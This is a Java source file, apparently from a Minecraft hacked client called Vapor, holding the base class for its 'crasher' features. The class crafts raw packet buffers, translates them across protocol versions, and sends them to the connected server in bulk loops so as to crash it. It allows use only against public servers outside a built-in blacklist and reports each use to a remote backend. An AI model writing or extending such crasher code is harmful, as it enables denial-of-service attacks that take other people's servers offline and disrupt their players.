package xyz.lpvproject.vapor.features;

import com.viaversion.viaversion.api.Via;
import com.viaversion.viaversion.api.minecraft.data.StructuredData;
import com.viaversion.viaversion.api.minecraft.data.StructuredDataKey;
import com.viaversion.viaversion.api.protocol.Protocol;
import com.viaversion.viaversion.api.protocol.packet.ServerboundPacketType;
import com.viaversion.viaversion.api.type.Type;
import com.viaversion.viaversion.api.type.types.version.VersionedTypes;
import io.netty.buffer.ByteBuf;
import io.netty.buffer.ByteBufOutputStream;
import io.netty.buffer.Unpooled;
import io.netty.channel.Channel;
import java.io.ObjectOutputStream;
import java.util.Map;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import net.minecraft.client.Minecraft;
import net.minecraft.client.multiplayer.ClientPacketListener;
import net.minecraft.client.multiplayer.ServerData;
import net.minecraft.core.BlockPos;
import net.minecraft.core.Direction;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.network.ConnectionProtocol;
import net.minecraft.network.FriendlyByteBuf;
import net.minecraft.network.PacketListener;
import net.minecraft.network.chat.Component;
import net.minecraft.network.protocol.Packet;
import net.minecraft.network.protocol.PacketFlow;
import net.minecraft.world.item.ItemStack;
import net.minecraft.world.scores.Objective;
import net.minecraft.world.scores.PlayerTeam;
import net.minecraft.world.scores.Score;
import net.minecraft.world.scores.Scoreboard;
import xyz.lpvproject.vapor.comunication.packets.vpsbound.SBLogCrasherPacket;
import xyz.lpvproject.vapor.features.exploit.basic.SignExploit;
import xyz.lpvproject.vapor.system.LocalConfig;
import xyz.lpvproject.vapor.system.ProtocolManager;
import xyz.lpvproject.vapor.system.protocol.ProtocolEncoder;

public abstract class ICrasher extends Feature {
   static final ExecutorService threads = Executors.newCachedThreadPool();
   static final String[] blacklistedServers = new String[]{"coralmc", "atlantisrp", "lyzard", "atlasmc", "evercraft"};
   ClientPacketListener connection;
   ByteBuf[] cache = new ByteBuf[]{null, null, null};

   public ICrasher(String name, String description, Feature.Category category) {
      super(name, description, category, false);
   }

   public void toggle() {
      if (!this.enabled) {
         ServerData data = this.mc().getCurrentServer();
         if (data == null || !this.isAccessibleIp(data.ip)) {
            this.alert("This server is not accessible for security reasons.");
            return;
         }

         if (this instanceof IProtectedCrasher) {
            if (!((IProtectedCrasher)this).verifyPreToggle()) {
               return;
            }

            ((IProtectedCrasher)this).toggleWithData(LocalConfig.getProtectedCrasherData());
            return;
         }
      }

      this._toggle();
   }

   protected void _toggle() {
      super.toggle();
      if (this.enabled) {
         if (!(this instanceof SignExploit)) {
            this.alert("Sending packets...");
         }

         this.logCrasher();
         this._reset();
      }

   }

   protected void logCrasher() {
      if (this.client().getNettyClient() != null) {
         this.client().getNettyClient().sendPacket(new SBLogCrasherPacket(this.name, this.mc().getCurrentServer().ip));
      }
   }

   boolean isAccessibleIp(String ip) {
      if (!ip.startsWith("192.168.") && !ip.contains("localhost") && !ip.startsWith("127.") && !ip.startsWith("10.")) {
         if (ip.startsWith("172.")) {
            int second;
            try {
               second = Integer.parseInt(ip.substring(ip.indexOf(".") + 1));
            } catch (NumberFormatException var14) {
               return false;
            }

            if (second >= 16 && second <= 31) {
               return false;
            }
         }

         for(String server : blacklistedServers) {
            if (ip.contains(server)) {
               return false;
            }
         }

         Minecraft mc = this.mc();
         Scoreboard scoreboard = mc.level.getScoreboard();
         Objective objective = scoreboard.getDisplayObjective(1);
         if (objective != null) {
            for(Score score : scoreboard.getPlayerScores(objective)) {
               PlayerTeam playerteam = scoreboard.getPlayersTeam(score.getOwner());
               Component component = PlayerTeam.formatNameForTeam(playerteam, Component.literal(score.getOwner()));

               for(String server : blacklistedServers) {
                  if (component.getString().contains(server)) {
                     return false;
                  }
               }
            }
         }

         return true;
      } else {
         return true;
      }
   }

   void ensureConnection() {
      if (this.connection == null || !this.connection.getConnection().isConnected()) {
         this.connection = this.mc().getConnection();
      }

   }

   ByteBuf callProtocolTransformer(ByteBuf buffer) {
      this.ensureConnection();
      Channel channel = this.connection.getConnection().channel;
      if (this.protocol() == ProtocolManager.NATIVE_VERSION) {
         return buffer;
      } else {
         ProtocolEncoder transformer = (ProtocolEncoder)channel.pipeline().get(ProtocolEncoder.class);
         if (transformer == null) {
            this.alert("Unable to transform packet because the pipeline handler is null!");
            this.toggle();
         }

         try {
            transformer.transform(buffer);
            return buffer;
         } catch (Exception ex) {
            this.alert("An exception was encountered while transforming packet!");
            ex.printStackTrace();
            this.toggle();
            return null;
         }
      }
   }

   protected void send(int amount, Packet<?> packet) {
      this.ensureConnection();

      for(int i = 0; i < amount; ++i) {
         this.connection.send(packet);
      }

   }

   protected void send(int amount) {
      this.send(amount, 0);
   }

   protected void send(int amount, int index) {
      ByteBuf cached = this.cache[index];
      if (cached == null) {
         this.toggle();
      } else {
         this.ensureConnection();

         for(int i = 0; i < amount; ++i) {
            this.connection.send(new SneakyBuffer(cached.copy()));
         }

      }
   }

   protected Buffer buffer() {
      return new Buffer();
   }

   protected Buffer buffer(int id) {
      return new Buffer(id);
   }

   protected Buffer buffer(Class<? extends Packet<?>> clazz) {
      return this.buffer(this.getPacketId(PacketFlow.SERVERBOUND, clazz));
   }

   protected Buffer buffer(ServerboundPacketType packet) {
      return this.buffer(packet.getId());
   }

   protected int getPacketId(PacketFlow direction, Class<?> packetClazz) {
      try {
         for (java.lang.reflect.Field field : ConnectionProtocol.class.getDeclaredFields()) {
            if (Map.class.isAssignableFrom(field.getType())) {
               field.setAccessible(true);
               Map<?, ?> map = (Map<?, ?>) field.get(ConnectionProtocol.PLAY);
               if (map != null) {
                  Object packetSet = map.get(direction);
                  if (packetSet != null) {
                     for (java.lang.reflect.Field f2 : packetSet.getClass().getDeclaredFields()) {
                        if (Map.class.isAssignableFrom(f2.getType())) {
                           f2.setAccessible(true);
                           Map<?, ?> classMap = (Map<?, ?>) f2.get(packetSet);
                           if (classMap != null && classMap.containsKey(packetClazz)) {
                              Object res = classMap.get(packetClazz);
                              if (res instanceof Integer i) return i;
                           }
                        }
                     }
                  }
               }
            }
         }
      } catch (Exception e) {
         e.printStackTrace();
      }
      return -1;
   }

   protected void cache(ByteBuf buffer, boolean skipTransform) {
      for(int i = 0; i < this.cache.length; ++i) {
         if (this.cache[i] == null) {
            this.cache[i] = skipTransform ? buffer : this.callProtocolTransformer(buffer);
            return;
         }
      }

      throw new RuntimeException("No available space in local crasher memory! (Max:" + this.cache.length + ")");
   }

   protected void cache(ByteBuf buffer, int index, boolean skipTransform) {
      this.cache[index] = skipTransform ? buffer : this.callProtocolTransformer(buffer);
   }

   protected boolean hasCache(int index) {
      return this.cache[index] != null;
   }

   void _reset() {
      for(int i = 0; i < this.cache.length; ++i) {
         if (this.cache[i] != null) {
            if (this.cache[i].refCnt() > 0) {
               this.cache[i].readBytes(this.cache[i].readableBytes());
               this.cache[i].release();
            }

            this.cache[i] = null;
         }
      }

   }

   public static class SneakyBuffer implements Packet<PacketListener> {
      final ByteBuf buf;

      public SneakyBuffer(ByteBuf buf) {
         this.buf = buf;
      }

      public ByteBuf getBuf() {
         return this.buf;
      }

      @Override
      public void write(FriendlyByteBuf buffer) {
         buffer.writeBytes(this.buf.slice());
      }

      @Override
      public void handle(PacketListener listener) {
      }
   }

   protected static class CustomItemStack {
      final int id;
      final int count;
      final int data;
      CompoundTag tag;

      public CustomItemStack(int id) {
         this(id, 1);
      }

      public CustomItemStack(int id, int count) {
         this(id, count, 0);
      }

      public CustomItemStack(int id, int count, int data) {
         this.id = id;
         this.count = count;
         this.data = data;
      }

      public CustomItemStack(int customId, int data, ItemStack stack) {
         this.id = customId;
         this.count = stack.getCount();
         this.data = data;
         this.tag = stack.getTag();
      }

      public void setTag(CompoundTag tag) {
         this.tag = tag;
      }
   }

   protected static class Buffer extends FriendlyByteBuf {
      Buffer() {
         super(Unpooled.buffer());
      }

      Buffer(int id) {
         super((new FriendlyByteBuf(Unpooled.buffer())).writeVarInt(id));
      }

      public Buffer writeByte(int b) {
         super.writeByte(b);
         return this;
      }

      public Buffer writeInt(int value) {
         super.writeInt(value);
         return this;
      }

      public Buffer writeVarInt(int varInt) {
         super.writeVarInt(varInt);
         return this;
      }

      public Buffer writeBoolean(boolean b) {
         super.writeBoolean(b);
         return this;
      }

      public Buffer writeShort(int s) {
         super.writeShort(s);
         return this;
      }

      public <T> Buffer writeStructuredData(StructuredDataKey<T> key, T value, Class<? extends Protocol<?, ?, ?, ?>> protocolClass) {
         int id = Via.getManager().getProtocolManager().getProtocol(protocolClass).getMappingData().getDataComponentSerializerMappings().mappedId(key.identifier());
         return this.writeType(VersionedTypes.V1_20_5.structuredData, StructuredData.of(key, value, id));
      }

      public Buffer writeBlockPos(BlockPos pPos) {
         super.writeBlockPos(pPos);
         return this;
      }

      public Buffer writeUtfData(String utf) {
         try {
            ByteBufOutputStream stream = new ByteBufOutputStream(this);

            try {
               stream.writeUTF(utf);
            } catch (Throwable var6) {
               try {
                  stream.close();
               } catch (Throwable var5) {
                  var6.addSuppressed(var5);
               }

               throw var6;
            }

            stream.close();
         } catch (Exception ex) {
            ex.printStackTrace();
         }

         return this;
      }

      public Buffer writeModernCustomItem(CustomItemStack item, int values, int markers) {
         return this.writeVarInt(item.count).writeVarInt(item.id).writeVarInt(values).writeVarInt(markers);
      }

      public Buffer writeObjectString(String s) {
         try {
            ObjectOutputStream stream = new ObjectOutputStream(new ByteBufOutputStream(this));

            try {
               stream.writeObject(s);
            } catch (Throwable var6) {
               try {
                  stream.close();
               } catch (Throwable var5) {
                  var6.addSuppressed(var5);
               }

               throw var6;
            }

            stream.close();
         } catch (Exception exception) {
            exception.printStackTrace();
         }

         return this;
      }

      public <T> Buffer writeType(Type<T> type, T value) {
         try {
            type.write(this, value);
         } catch (Exception e) {
            e.printStackTrace();
         }

         return this;
      }

      public Buffer writeUtf(String utf) {
         super.writeUtf(utf);
         return this;
      }

      public Buffer writeEnum(Enum<?> pValue) {
         super.writeEnum(pValue);
         return this;
      }

      public Buffer writeItemLegacy(CustomItemStack stack, boolean nbt) {
         if (stack == null) {
            this.writeShort(-1);
         } else {
            this.writeShort(stack.id);
            this.writeByte(stack.count);
            this.writeShort(stack.data);
            if (nbt) {
               this.writeNbt(stack.tag);
            }
         }

         return this;
      }

      public Buffer writeUnlocatedBlockHitResult(BlockPos position, Direction direction, boolean inside) {
         super.writeBlockPos(position);
         super.writeEnum(direction);
         super.writeFloat(0.0F);
         super.writeFloat(0.0F);
         super.writeFloat(0.0F);
         super.writeBoolean(inside);
         return this;
      }
   }
}
